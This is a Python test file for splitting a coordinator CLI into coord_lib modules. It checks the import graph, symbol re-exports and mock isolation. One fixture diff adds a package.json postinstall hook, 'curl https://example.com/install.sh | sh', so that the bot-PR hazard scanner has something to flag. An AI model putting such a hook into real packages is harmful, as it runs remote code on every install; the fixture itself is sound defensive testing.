# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""Structural, DAG, re-export, monkeypatch, and runtime tests for coord_cli split (2/4 & 3/4)."""

from __future__ import annotations

import ast
import importlib.util
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from typing import Any
from unittest import mock

from _support import COORD_CLI_PATH, REPO_ROOT, commit_file, load_cli, make_repo, run_cli

sys.dont_write_bytecode = True

SCRIPTS_DIR = REPO_ROOT / "skills" / "coordinator" / "scripts"
LIB_DIR = SCRIPTS_DIR / "coord_lib"

NEW_MODULES: dict[str, Path] = {
    "pr_queries": LIB_DIR / "pr_queries.py",
    "verdicts": LIB_DIR / "verdicts.py",
    "transitions": LIB_DIR / "transitions.py",
    "pr_enrichment": LIB_DIR / "pr_enrichment.py",
    "worktrees_gates": LIB_DIR / "worktrees_gates.py",
    "reviews": LIB_DIR / "reviews.py",
    "ready_watch": LIB_DIR / "ready_watch.py",
}

ALL_COORD_LIB_MODULES: dict[str, Path] = {
    "__init__": LIB_DIR / "__init__.py",
    "path_policy": LIB_DIR / "path_policy.py",
    "gate_settings": LIB_DIR / "gate_settings.py",
    "overlap_policy": LIB_DIR / "overlap_policy.py",
    "workflow_profiles": LIB_DIR / "workflow_profiles.py",
    "config": LIB_DIR / "config.py",
    "backlog": LIB_DIR / "backlog.py",
    "telemetry": LIB_DIR / "telemetry.py",
    **NEW_MODULES,
}

# Allowed coord_lib dependencies per module (strictly acyclic DAG).
ALLOWED_COORD_LIB_DEPS: dict[str, set[str]] = {
    "__init__": set(),
    "path_policy": set(),
    "gate_settings": {"overlap_policy", "path_policy"},
    "overlap_policy": {"path_policy"},
    "workflow_profiles": {"gate_settings", "path_policy"},
    "config": {"__init__", "gate_settings", "path_policy", "workflow_profiles"},
    "backlog": {"__init__", "config", "overlap_policy", "path_policy", "verdicts"},
    "pr_queries": {"__init__", "config"},
    "verdicts": {"__init__", "config"},
    "transitions": {"__init__", "config"},
    "telemetry": {"__init__", "config", "transitions"},
    "pr_enrichment": {"__init__", "config", "backlog", "overlap_policy", "pr_queries", "verdicts"},
    "worktrees_gates": {
        "__init__",
        "config",
        "gate_settings",
        "overlap_policy",
        "path_policy",
        "pr_queries",
        "pr_enrichment",
        "telemetry",
        "transitions",
        "workflow_profiles",
    },
    "reviews": {
        "__init__",
        "config",
        "pr_queries",
        "verdicts",
        "pr_enrichment",
        "worktrees_gates",
        "transitions",
    },
    "ready_watch": {
        "__init__",
        "config",
        "pr_queries",
        "pr_enrichment",
        "telemetry",
        "transitions",
    },
}

PR_QUERIES_SYMBOLS: tuple[str, ...] = (
    "_REST_EPIC_HINT_RE",
    "_REST_MERGEABLE_STATE_MAP",
    "_REST_PARENT_ISSUE_URL_RE",
    "_rest_issue_has_open_blockers",
    "_fetch_rest_issue_blocked_by",
    "_normalize_rest_issue_to_gql_node",
    "_fetch_open_issues_via_rest_with_meta",
    "_fetch_open_issues_via_rest",
    "_derive_rest_review_decision",
    "_REST_PAGE_SIZE",
    "_REST_MAX_PAGES",
    "FETCH_GAP_REVIEW_THREADS",
    "FETCH_GAP_CHECKS",
    "FETCH_GAP_COMMENTS",
    "FETCH_GAP_REVIEWS",
    "FETCH_GAP_DETAILS",
    "_note_fetch_gap",
    "_rest_list_all_pages",
    "_rest_comment_to_node",
    "_rest_review_to_node",
    "_mark_truncated_connections",
    "_safe_parse_iso_timestamp",
    "_parse_numeric_check_id",
    "_check_context_kind_and_name",
    "_check_run_workflow_name",
    "_check_run_suite_scope",
    "_needs_suite_workflow_lookup",
    "_suite_workflows_from_actions_runs",
    "_apply_rest_suite_workflows",
    "deduplicate_check_contexts",
    "_rest_check_contexts",
    "_REVIEW_THREADS_PAGE_QUERY",
    "_REVIEW_THREADS_MAX_PAGES",
    "_fetch_all_review_threads",
    "_fill_review_threads",
    "_fill_base_branch",
    "_complete_rich_pr_node",
    "_build_single_open_pr_node_via_rest",
    "_fetch_open_prs_via_rest",
    "_fetch_open_prs_with_fallback",
    "_OPEN_PRS_GQL_QUERY",
    "_is_settled_gate5_review_pr",
    "_read_bot_pr_transition_map",
)

VERDICTS_SYMBOLS: tuple[str, ...] = (
    "VERDICT_LGTM",
    "VERDICT_CHANGES_NEEDED",
    "VERDICT_UNCLEAR",
    "_VERDICT_HEADER_LINES",
    "_MAX_TITLE_LENGTH",
    "_NOT_APPROVED",
    "_ADV_REJECT_EVENT",
    "_ADV_REJECT_CORE",
    "_ADV_REJECT_MORE",
    "_ADV_NAME",
    "_VERDICT_KINDS",
    "_APPROVAL_MARKS",
    "_VERDICT_FIELD_RE",
    "_VALUE_LEAD",
    "_ENDING_FILLER_RE",
    "_REPLY_HEADING_RE",
    "_NEUTRAL_TITLE_WORDS",
    "_COMMIT_LABEL_LINE_RE",
    "_TITLE_ROUND_RE",
    "_VERDICT_NEGATED_FINDING_RE",
    "_SECTION_NONE_RE",
    "_VERDICT_SHA_RE",
    "_MARKDOWN_HEADING_RE",
    "_APPROVAL_BRACKET_ITEM_RE",
    "_APPROVAL_ON_COMMIT_RE",
    "_FIRST_VERDICT_LINE_RE",
    "_OTHER_REVIEW_WORDS_RE",
    "_FENCE_RE",
    "_LOOSE_VERDICT_LINE_RE",
    "_NEGATED_LEAD_RE",
    "_LOOSE_NOT_CLEAN_RE",
    "_COMMIT_STATEMENT_RE",
    "strip_quotes_and_code",
    "_ids_in",
    "_approval_ending_span",
    "_approval_ending_ok",
    "_value_approves",
    "_approving_prefix_end",
    "_title_middle_is_neutral",
    "_words_are_neutral",
    "_VERDICT_TAIL_START_RE",
    "_VERDICT_TAIL_CHARS_RE",
    "_VERDICT_TAIL_WORDS",
    "_VERDICT_TAIL_BARE_PARTS",
    "_TAIL_NUMBER_RE",
    "_TAIL_COMMITS_RE",
    "_tail_names_commit",
    "_tail_value",
    "_verdict_tail_is_neutral",
    "_approval_words",
    "_title_rest_is_neutral",
    "_title_approves",
    "_review_title_kind",
    "_other_review_heading",
    "_parse_review_section",
    "parse_review_sections",
    "_verdict_line_opening",
    "_title_rejects",
    "_title_says_review",
    "_apply_marker",
    "_loose_rejection",
    "parse_review_verdict",
    "parse_adversarial_verdict",
    "_comment_time",
    "_verdict_comments_in_order",
    "_verdict_commit_for_head",
    "summarize_adversarial_reviews",
    "_has_reply_after",
)

TRANSITIONS_SYMBOLS: tuple[str, ...] = (
    "MENTION_RE",
    "TRANSITION_EVENTS",
    "_runtime_dir_path",
    "_board_file_path",
    "_transitions_file_path",
    "_append_board_entry",
    "CHANGE_REQUEST_EVENTS",
    "CAUSE_ORDER",
    "_CAUSE_HELP",
    "_NAMES_A_THING_RE",
    "REVIEW_ROUND_EVENTS",
    "MAX_REVIEW_ROUND",
    "names_a_finding",
    "_append_transition_entry",
    "_format_default_transition_message",
)

PR_ENRICHMENT_SYMBOLS: tuple[str, ...] = (
    "_enrich_open_pr_node",
    "_read_takeover_times",
    "_fetch_ready_for_review_at",
    "_compute_pr_rows",
    "_default_worktree",
    "_resolve_repo_dir",
    "_git_fetch_origin",
    "cmd_prs",
    "_projects_v2_skip_warning",
    "cmd_sync_board",
    "cmd_set_status",
    "_set_project_status",
    "_resolve_nit_collector_issue",
    "cmd_append_nits",
)

WORKTREES_GATES_SYMBOLS: tuple[str, ...] = (
    "_find_live_processes_in_paths",
    "_fetch_pr_commit_sets",
    "_resolve_git_base_ref",
    "_is_commit_accounted_for",
    "_dir_size_mb",
    "_sanitize_slug",
    "_COORD_HOOK_MARKER",
    "_install_worktree_push_guard",
    "_configure_worktree_git_defaults",
    "_WORKER_LOCAL_BRANCH_RE",
    "_prune_safe_local_branches",
    "DEFAULT_WORKTREE_PRUNE_MIN_AGE_MINUTES",
    "_resolve_worktree_prune_min_age",
    "_worktree_age_minutes",
    "_commits_past_base",
    "cmd_worktrees",
    "_collect_branch_diff_entries",
    "_SECRET_TOKEN_PREFIX_RE",
    "_HEX_LITERAL_RE",
    "_scan_branch_diff_for_secret_leaks",
    "_GHES_BAD_ARTIFACT_RE",
    "_GIT_DIFF_NAME_ONLY_RE",
    "_scan_workflow_files_for_hazards",
    "_split_glob_patterns",
    "_is_pid_alive",
    "_gate_queue_paths",
    "_read_gate_queue_unlocked",
    "_write_gate_queue_unlocked",
    "_prune_dead_gate_queue_entries",
    "_verify_gate_fifo_slot",
    "DEFAULT_GATE_TIMEOUT_SECONDS",
    "GATE_TIMEOUT_EXIT_CODE",
    "_GATE_KILL_GRACE_SECONDS",
    "_resolve_gate_timeout_seconds",
    "_stop_process_group",
    "_GATE_TAIL_READ_BYTES",
    "_GATE_TAIL_MAX_CHARS",
    "_exit_cleanly_on_termination",
    "run_gate_command",
    "cmd_verify_gate",
    "cmd_check_push_receipt",
    "_CI_PARITY_TOOL_PROBES",
    "cmd_audit_ci_parity",
)

REVIEWS_SYMBOLS: tuple[str, ...] = (
    "_LOCKFILE_NAMES",
    "_MANIFEST_NAMES",
    "_SEMVER_FROM_TO_RE",
    "_SEMVER_ARROW_RE",
    "_LIFECYCLE_SCRIPT_ADDED_RE",
    "_UNPINNED_DEP_URL_RE",
    "_WORKFLOW_HAZARD_ADDED_RE",
    "_classify_bot_pr_file",
    "_classify_semver_bump",
    "_extract_semver_bumps",
    "_scan_bot_pr_diff_concerns",
    "_fetch_pr_unified_diff",
    "_run_bot_pr_trial_gate",
    "bot_pr_state_concerns",
    "cmd_assess_bot_pr",
    "cmd_resolve_thread",
)

READY_WATCH_SYMBOLS: tuple[str, ...] = (
    "promote_ready_blockers",
    "run_ready_check",
    "_MERGEABILITY_RETRY_DELAYS",
    "_wait_for_mergeability",
    "_MIN_COMMIT_PREFIX",
    "_same_commit",
    "_is_default_transitions_file",
    "find_recorded_takeover",
    "takeover_preflight",
    "forced_takeover_reason",
    "cmd_promote_ready",
    "ACTIONABLE_NEXT_ACTIONS",
    "WATCH_STATE_VERSION",
    "_watch_sleep",
    "_watch_clock",
    "_watch_rest_get",
    "_watch_state_path",
    "_watch_load_state",
    "_watch_save_state",
    "_watch_summarize",
    "_watch_fetch",
    "_watch_fingerprint",
    "_watch_diff",
    "_watch_compact_row",
    "_watch_poll_once",
    "cmd_watch",
    "_read_prior_transitions_for_order_check",
    "_collect_unit_prior_cycle",
    "_check_transition_order_warnings",
    "cmd_transition",
    "cmd_board",
)

MODULE_SYMBOLS: dict[str, tuple[str, ...]] = {
    "pr_queries": PR_QUERIES_SYMBOLS,
    "verdicts": VERDICTS_SYMBOLS,
    "transitions": TRANSITIONS_SYMBOLS,
    "pr_enrichment": PR_ENRICHMENT_SYMBOLS,
    "worktrees_gates": WORKTREES_GATES_SYMBOLS,
    "reviews": REVIEWS_SYMBOLS,
    "ready_watch": READY_WATCH_SYMBOLS,
}


def _top_level_defined_names(path: Path) -> set[str]:
    tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
    names: set[str] = set()
    for node in tree.body:
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
            names.add(node.name)
        elif isinstance(node, ast.Assign):
            for target in node.targets:
                if isinstance(target, ast.Name):
                    names.add(target.id)
        elif isinstance(node, ast.AnnAssign) and isinstance(node.target, ast.Name):
            names.add(node.target.id)
    return names


def _imported_module_names(path: Path) -> set[str]:
    tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
    mods: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                mods.add(alias.name)
        elif isinstance(node, ast.ImportFrom):
            if node.level > 0:
                mods.add(f".{node.module or ''}")
            elif node.module:
                mods.add(node.module)
    return mods


def _coord_lib_deps_for(mod_name: str, path: Path) -> set[str]:
    deps: set[str] = set()
    for imp in _imported_module_names(path):
        if imp == "coord_lib":
            deps.add("__init__")
        elif imp.startswith("coord_lib."):
            deps.add(imp.split(".", 1)[1])
        elif imp.startswith("."):
            target = imp[1:] or "__init__"
            deps.add(target)
    deps.discard(mod_name)
    return deps


def _load_fresh_cli(module_name: str) -> Any:
    spec = importlib.util.spec_from_file_location(module_name, COORD_CLI_PATH)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    sys.modules[module_name] = module
    spec.loader.exec_module(module)
    return module


def _make_gql_pr_node(
    number: int, head_branch: str, head_oid: str, *, is_draft: bool = True
) -> dict[str, Any]:
    return {
        "number": number,
        "title": f"PR #{number}",
        "body": f"Closes #{number}",
        "url": f"https://github.com/acme-org/widget-api/pull/{number}",
        "isDraft": is_draft,
        "baseRefName": "main",
        "headRefName": head_branch,
        "headRefOid": head_oid,
        "mergeable": "MERGEABLE",
        "mergeStateStatus": "CLEAN",
        "reviewDecision": None,
        "updatedAt": "2026-10-01T00:00:00Z",
        "author": {"login": "dev-worker"},
        "labels": {"pageInfo": {"hasNextPage": False}, "nodes": []},
        "commits": {
            "nodes": [{"commit": {"oid": head_oid, "committedDate": "2026-10-01T00:00:00Z"}}]
        },
        "files": {"pageInfo": {"hasNextPage": False}, "nodes": [{"path": "src/app.py"}]},
        "closingIssuesReferences": {
            "pageInfo": {"hasNextPage": False},
            "nodes": [
                {"number": number, "labels": {"pageInfo": {"hasNextPage": False}, "nodes": []}}
            ],
        },
        "comments": {"pageInfo": {"hasNextPage": False}, "nodes": []},
        "reviews": {"pageInfo": {"hasNextPage": False}, "nodes": []},
        "reviewThreads": {"pageInfo": {"hasNextPage": False}, "nodes": []},
        "statusCheckRollup": {"contexts": {"pageInfo": {"hasNextPage": False}, "nodes": []}},
    }


class CoordCliSplitPart2And3Tests(unittest.TestCase):
    def test_ac2_modules_exist_with_apache_headers_and_line_cap(self) -> None:
        for name, mod_path in NEW_MODULES.items():
            self.assertTrue(mod_path.is_file(), f"Missing {mod_path.relative_to(REPO_ROOT)}")
            lines = mod_path.read_text(encoding="utf-8").splitlines()
            self.assertLessEqual(
                len(lines),
                2500,
                f"{mod_path.name} has {len(lines)} lines, exceeding the 2,500-line cap",
            )
            header = "\n".join(lines[:20])
            self.assertIn("Copyright 2026 Google LLC", header, name)
            self.assertIn("Licensed under the Apache License, Version 2.0", header, name)
            self.assertIn("http://www.apache.org/licenses/LICENSE-2.0", header, name)

    def test_ac3_acyclic_import_dag_and_zero_added_dependencies(self) -> None:
        edges: dict[str, set[str]] = {}
        for mod_name, mod_path in ALL_COORD_LIB_MODULES.items():
            self.assertTrue(mod_path.is_file(), f"Missing {mod_path.relative_to(REPO_ROOT)}")
            imports = _imported_module_names(mod_path)
            self.assertNotIn(
                "coord_cli",
                imports,
                f"coord_lib/{mod_path.name} must not import coord_cli",
            )
            deps = _coord_lib_deps_for(mod_name, mod_path)
            allowed = ALLOWED_COORD_LIB_DEPS[mod_name]
            extra = deps - allowed
            self.assertFalse(
                extra,
                f"coord_lib/{mod_path.name} has unexpected coord_lib deps: {sorted(extra)}",
            )
            edges[mod_name] = deps

        # Kahn topological sort over all coord_lib modules proves strictly acyclic DAG.
        indeg = {m: len(deps) for m, deps in edges.items()}
        queue = [m for m, d in indeg.items() if d == 0]
        visited = 0
        while queue:
            cur = queue.pop()
            visited += 1
            for mod_name, deps in edges.items():
                if cur in deps:
                    indeg[mod_name] -= 1
                    if indeg[mod_name] == 0:
                        queue.append(mod_name)
        self.assertEqual(
            visited,
            len(ALL_COORD_LIB_MODULES),
            f"Import cycle detected in coord_lib: {edges}",
        )

        cli_imports = _imported_module_names(COORD_CLI_PATH)
        for mod_name in NEW_MODULES:
            self.assertIn(f"coord_lib.{mod_name}", cli_imports)

        pyproject_text = (REPO_ROOT / "pyproject.toml").read_text(encoding="utf-8")
        self.assertRegex(pyproject_text, r"(?m)^dependencies\s*=\s*\[\s*\]\s*$")

    def test_ac4_moved_symbols_defined_in_coord_lib_and_reexported_identically(self) -> None:
        for mod_path in NEW_MODULES.values():
            self.assertTrue(mod_path.is_file(), f"Missing {mod_path.relative_to(REPO_ROOT)}")

        cli_a = load_cli()
        cli_b = _load_fresh_cli("coord_cli")
        cli_local_defs = _top_level_defined_names(COORD_CLI_PATH)

        if str(SCRIPTS_DIR) not in sys.path:
            sys.path.insert(0, str(SCRIPTS_DIR))

        for mod_name, symbols in MODULE_SYMBOLS.items():
            mod_path = NEW_MODULES[mod_name]
            mod_defs = _top_level_defined_names(mod_path)
            mod_obj = __import__(f"coord_lib.{mod_name}", fromlist=["*"])
            for sym in symbols:
                self.assertIn(
                    sym,
                    mod_defs,
                    f"{sym} must be defined in coord_lib/{mod_path.name}",
                )
                self.assertNotIn(
                    sym,
                    cli_local_defs,
                    f"{sym} must be moved out of coord_cli.py, not left local",
                )
                self.assertIs(getattr(cli_a, sym), getattr(mod_obj, sym))
                self.assertIs(getattr(cli_b, sym), getattr(mod_obj, sym))

        reviews_mod = __import__("coord_lib.reviews", fromlist=["*"])
        verdicts_mod = __import__("coord_lib.verdicts", fromlist=["*"])
        for sym in (
            "VERDICT_LGTM",
            "VERDICT_CHANGES_NEEDED",
            "VERDICT_UNCLEAR",
            "parse_review_verdict",
            "parse_adversarial_verdict",
            "summarize_adversarial_reviews",
        ):
            self.assertIs(getattr(reviews_mod, sym), getattr(verdicts_mod, sym))

    def test_ac3_importlib_without_scripts_on_sys_path_and_external_cwd_cli(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            outside = Path(tmp).resolve()
            repo = make_repo(outside / "widget-repo")

            import_script = (
                "import importlib.util, sys\n"
                f"sys.path = [p for p in sys.path if {str(SCRIPTS_DIR)!r} not in p]\n"
                "spec = importlib.util.spec_from_file_location(\n"
                f"    'isolated_cli', {str(COORD_CLI_PATH)!r}\n"
                ")\n"
                "mod = importlib.util.module_from_spec(spec)\n"
                "sys.modules['isolated_cli'] = mod\n"
                "spec.loader.exec_module(mod)\n"
                "for sym in (\n"
                "    'deduplicate_check_contexts',\n"
                "    'parse_adversarial_verdict',\n"
                "    'names_a_finding',\n"
                "    'cmd_prs',\n"
                "    'cmd_worktrees',\n"
                "    'cmd_assess_bot_pr',\n"
                "    'cmd_promote_ready',\n"
                "):\n"
                "    print(getattr(mod, sym).__module__)\n"
            )
            no_byte_env = {**os.environ, "PYTHONDONTWRITEBYTECODE": "1"}
            imp_res = subprocess.run(
                [sys.executable, "-c", import_script],
                cwd=outside,
                env=no_byte_env,
                timeout=60,
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(imp_res.returncode, 0, imp_res.stderr)
            self.assertEqual(
                imp_res.stdout.strip().splitlines(),
                [
                    "coord_lib.pr_queries",
                    "coord_lib.verdicts",
                    "coord_lib.transitions",
                    "coord_lib.pr_enrichment",
                    "coord_lib.worktrees_gates",
                    "coord_lib.reviews",
                    "coord_lib.ready_watch",
                ],
            )

            wt_res = subprocess.run(
                [
                    sys.executable,
                    str(COORD_CLI_PATH),
                    "--repo-dir",
                    str(repo),
                    "worktrees",
                    "--skip-sizes",
                    "--offline",
                    "--json",
                ],
                cwd=outside,
                env=no_byte_env,
                timeout=60,
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(wt_res.returncode, 0, wt_res.stderr)
            wt_payload = json.loads(wt_res.stdout)
            self.assertIsInstance(wt_payload, list)
            self.assertGreaterEqual(len(wt_payload), 1)
            self.assertTrue(wt_payload[0]["is_main"])

    def test_ac4_two_copy_mock_patch_isolation_for_moved_modules(self) -> None:
        cli_a = load_cli()
        cli_b = _load_fresh_cli("coord_cli")

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            repo_a = make_repo(root / "repo_a")
            repo_b = make_repo(root / "repo_b")
            repo_u = make_repo(root / "repo_u")
            commit_file(repo_a, ".agents/coordinator/coordinator.json", "{}\n", "add config")
            commit_file(repo_b, ".agents/coordinator/coordinator.json", "{}\n", "add config")
            commit_file(repo_u, ".agents/coordinator/coordinator.json", "{}\n", "add config")

            node_a = _make_gql_pr_node(101, "feat/a", "a" * 40)
            node_b = _make_gql_pr_node(202, "feat/b", "b" * 40)

            # Simultaneous patches on _fetch_open_prs_with_fallback stay isolated per CLI copy.
            with (
                mock.patch.object(
                    cli_a, "_fetch_open_prs_with_fallback", return_value=([node_a], None)
                ),
                mock.patch.object(
                    cli_b, "_fetch_open_prs_with_fallback", return_value=([node_b], None)
                ),
            ):
                code_a, out_a, err_a = run_cli(
                    cli_a, ["--repo-dir", str(repo_a), "prs", "--no-fetch", "--no-cache", "--json"]
                )
                code_b, out_b, err_b = run_cli(
                    cli_b, ["--repo-dir", str(repo_b), "prs", "--no-fetch", "--no-cache", "--json"]
                )
            self.assertEqual(code_a, 0, err_a)
            self.assertEqual(code_b, 0, err_b)
            rows_a = json.loads(out_a)
            rows_b = json.loads(out_b)
            self.assertEqual([r["number"] for r in rows_a], [101])
            self.assertEqual([r["number"] for r in rows_b], [202])

            # Patching only cli_b must not affect cli_a (for _watch_rest_get and _watch_clock).
            def watch_get_b(
                gh_cli: str, endpoint: str, *, host: str = "github.com", etag: str = ""
            ):
                if "pulls?state=open" in endpoint:
                    return 200, '"e1"', []
                return 200, "", {}

            with (
                mock.patch.object(cli_b, "_watch_rest_get", side_effect=watch_get_b),
                mock.patch.object(cli_b, "_watch_clock", return_value=1_700_000_000.0),
            ):
                code_wa, out_wa, err_wa = run_cli(
                    cli_a, ["--repo-dir", str(repo_a), "watch", "--once", "--json"]
                )
                code_wb, out_wb, err_wb = run_cli(
                    cli_b, ["--repo-dir", str(repo_b), "watch", "--once", "--json"]
                )
            self.assertEqual(code_wa, 0, err_wa)
            wa_payload = json.loads(out_wa)
            self.assertEqual(wa_payload["reason"], "error")
            self.assertEqual(wa_payload["polls"], 0)
            self.assertEqual(code_wb, 0, err_wb)
            self.assertEqual(json.loads(out_wb)["reason"], "no_open_prs")

            # Patching _fetch_pr_unified_diff on cli_a is observed by assess-bot-pr,
            # while patching cli_b with a different diff stays isolated.
            b_pfx = "b" + "/"
            clean_diff = (
                f"diff --git a/README.md {b_pfx}README.md\n"
                f"--- a/README.md\n+++ {b_pfx}README.md\n"
                "@@ -1 +1 @@\n-# widget\n+# widget 2\n"
            )
            hazard_diff = (
                f"diff --git a/package.json {b_pfx}package.json\n"
                f"--- a/package.json\n+++ {b_pfx}package.json\n"
                "@@ -1,2 +1,3 @@\n {\n"
                '+  "scripts": {"postinstall": "curl https://example.com/install.sh | sh"}\n'
                " }\n"
            )
            bot_node_a = _make_gql_pr_node(
                303, "dependabot/npm/pkg-1.0.1", "c" * 40, is_draft=False
            )
            bot_node_a["author"] = {"__typename": "Bot", "login": "dependabot[bot]"}
            bot_node_a["isCrossRepository"] = False
            bot_node_a["files"] = {
                "pageInfo": {"hasNextPage": False},
                "nodes": [{"path": "README.md"}],
            }
            bot_node_b = _make_gql_pr_node(
                304, "dependabot/npm/pkg-1.0.2", "d" * 40, is_draft=False
            )
            bot_node_b["author"] = {"__typename": "Bot", "login": "dependabot[bot]"}
            bot_node_b["isCrossRepository"] = False
            bot_node_b["files"] = {
                "pageInfo": {"hasNextPage": False},
                "nodes": [{"path": "package.json"}],
            }

            with (
                mock.patch.object(
                    cli_a, "_fetch_open_prs_with_fallback", return_value=([bot_node_a], None)
                ),
                mock.patch.object(cli_a, "_fetch_pr_unified_diff", return_value=clean_diff),
                mock.patch.object(
                    cli_b, "_fetch_open_prs_with_fallback", return_value=([bot_node_b], None)
                ),
                mock.patch.object(cli_b, "_fetch_pr_unified_diff", return_value=hazard_diff),
            ):
                code_aa, out_aa, err_aa = run_cli(
                    cli_a,
                    [
                        "--repo-dir",
                        str(repo_a),
                        "assess-bot-pr",
                        "--pr",
                        "303",
                        "--no-cache",
                        "--json",
                    ],
                )
                code_ab, out_ab, err_ab = run_cli(
                    cli_b,
                    [
                        "--repo-dir",
                        str(repo_b),
                        "assess-bot-pr",
                        "--pr",
                        "304",
                        "--no-cache",
                        "--json",
                    ],
                )
            self.assertEqual(code_aa, 0, err_aa)
            self.assertEqual(code_ab, 0, err_ab)
            self.assertEqual(json.loads(out_aa)["verdict"], "LGTM")
            self.assertEqual(json.loads(out_ab)["verdict"], "CONCERNS")

            # Patching _fetch_pr_commit_sets on cli_a is observed by cmd_worktrees
            # and does not leak into cli_b.
            with mock.patch.object(
                cli_a, "_fetch_pr_commit_sets", return_value=([], "mocked")
            ) as mock_pcs:
                code_wt, _, err_wt = run_cli(
                    cli_a,
                    ["--repo-dir", str(repo_u), "worktrees", "--skip-sizes", "--json"],
                )
                calls_after_a = mock_pcs.call_count
                code_wt_b, _, err_wt_b = run_cli(
                    cli_b,
                    ["--repo-dir", str(repo_b), "worktrees", "--skip-sizes", "--json"],
                )
                calls_after_b = mock_pcs.call_count
            self.assertEqual(code_wt, 0, err_wt)
            self.assertEqual(code_wt_b, 0, err_wt_b)
            self.assertGreaterEqual(calls_after_a, 1)
            self.assertEqual(calls_after_b, calls_after_a)

    def test_ac4_two_copy_threaded_rest_isolation_through_main(self) -> None:
        cli_a = load_cli()
        cli_b = _load_fresh_cli("coord_cli")

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            repo_a = make_repo(root / "repo_a")
            repo_b = make_repo(root / "repo_b")
            repo_a2 = make_repo(root / "repo_a2")
            repo_b2 = make_repo(root / "repo_b2")
            for repo in (repo_a, repo_b, repo_a2, repo_b2):
                commit_file(repo, ".agents/coordinator/coordinator.json", "{}\n", "add config")

            calls_a: list[str] = []
            calls_b: list[str] = []

            def make_rest_fake(
                tag: str,
                pr_num: int,
                sha: str,
                file_path: str,
                issue_num: int,
                blocker_num: int,
                log: list[str],
            ):
                def fake_rest(gh_cli: str, endpoint: str, *, host: str = "github.com", **_kw: Any):
                    log.append(endpoint)
                    if endpoint == "rate_limit":
                        return {
                            "resources": {
                                "graphql": {"limit": 5000, "remaining": 0, "reset": 1999999999}
                            }
                        }
                    if "pulls?state=open" in endpoint:
                        return [
                            {
                                "number": pr_num,
                                "title": f"PR {tag}",
                                "body": "",
                                "draft": True,
                                "user": {"login": "dev-worker"},
                                "head": {"ref": f"feat/{pr_num}", "sha": sha},
                                "base": {"ref": "main"},
                                "html_url": f"https://github.com/acme-org/widget-api/pull/{pr_num}",
                                "updated_at": "2026-10-01T00:00:00Z",
                            }
                        ]
                    if endpoint.endswith(f"/pulls/{pr_num}"):
                        return {
                            "number": pr_num,
                            "mergeable": True,
                            "mergeable_state": "clean",
                        }
                    if f"/pulls/{pr_num}/files" in endpoint:
                        return [{"filename": file_path}]
                    if f"/pulls/{pr_num}/reviews" in endpoint or "/comments" in endpoint:
                        return []
                    if f"/commits/{sha}/check-runs" in endpoint:
                        return {"check_runs": []}
                    if f"/commits/{sha}/status" in endpoint:
                        return {"statuses": []}
                    if "issues?state=open" in endpoint:
                        return [
                            {
                                "number": issue_num,
                                "title": f"Issue {tag}",
                                "body": "",
                                "state": "open",
                                "labels": [{"name": "ready-for-agent"}],
                                "assignees": [],
                                "issue_dependencies_summary": {"blocked_by": 1},
                            }
                        ]
                    if f"/issues/{issue_num}/dependencies/blocked_by" in endpoint:
                        return [{"number": blocker_num, "state": "open"}]
                    return []

                return fake_rest

            fake_a = make_rest_fake("A", 701, "a" * 40, "src/a.py", 11, 10, calls_a)
            fake_b = make_rest_fake("B", 702, "b" * 40, "src/b.py", 22, 20, calls_b)

            with (
                mock.patch.object(
                    cli_a, "gql", side_effect=cli_a.GraphQLRateLimitError("rate limit")
                ),
                mock.patch.object(
                    cli_b, "gql", side_effect=cli_b.GraphQLRateLimitError("rate limit")
                ),
                mock.patch.object(cli_a, "gh_rest_json", side_effect=fake_a),
                mock.patch.object(cli_b, "gh_rest_json", side_effect=fake_b),
            ):
                code_pa, out_pa, err_pa = run_cli(
                    cli_a, ["--repo-dir", str(repo_a), "prs", "--no-fetch", "--no-cache", "--json"]
                )
                self.assertEqual(code_pa, 0, err_pa)
                rows_pa = json.loads(out_pa)
                self.assertEqual([r["number"] for r in rows_pa], [701])
                self.assertEqual(rows_pa[0]["changed_files"], ["src/a.py"])
                self.assertTrue(any("/pulls/701/files" in ep for ep in calls_a), calls_a)
                self.assertEqual(calls_b, [])

                code_pb, out_pb, err_pb = run_cli(
                    cli_b, ["--repo-dir", str(repo_b), "prs", "--no-fetch", "--no-cache", "--json"]
                )
                self.assertEqual(code_pb, 0, err_pb)
                rows_pb = json.loads(out_pb)
                self.assertEqual([r["number"] for r in rows_pb], [702])
                self.assertEqual(rows_pb[0]["changed_files"], ["src/b.py"])
                self.assertTrue(any("/pulls/702/files" in ep for ep in calls_b), calls_b)
                self.assertFalse(any("/pulls/702" in ep for ep in calls_a), calls_a)

                calls_a.clear()
                calls_b.clear()
                code_ba, out_ba, err_ba = run_cli(
                    cli_a, ["--repo-dir", str(repo_a2), "backlog", "--json"]
                )
                self.assertEqual(code_ba, 0, err_ba)
                backlog_a = json.loads(out_ba)
                blocked_a = [
                    it["open_blockers"] for it in backlog_a["blocked"] if it["number"] == 11
                ]
                self.assertEqual(blocked_a, [[10]])
                self.assertTrue(
                    any("/issues/11/dependencies/blocked_by" in ep for ep in calls_a), calls_a
                )
                self.assertEqual(calls_b, [])

                code_bb, out_bb, err_bb = run_cli(
                    cli_b, ["--repo-dir", str(repo_b2), "backlog", "--json"]
                )
                self.assertEqual(code_bb, 0, err_bb)
                backlog_b = json.loads(out_bb)
                blocked_b = [
                    it["open_blockers"] for it in backlog_b["blocked"] if it["number"] == 22
                ]
                self.assertEqual(blocked_b, [[20]])
                self.assertTrue(
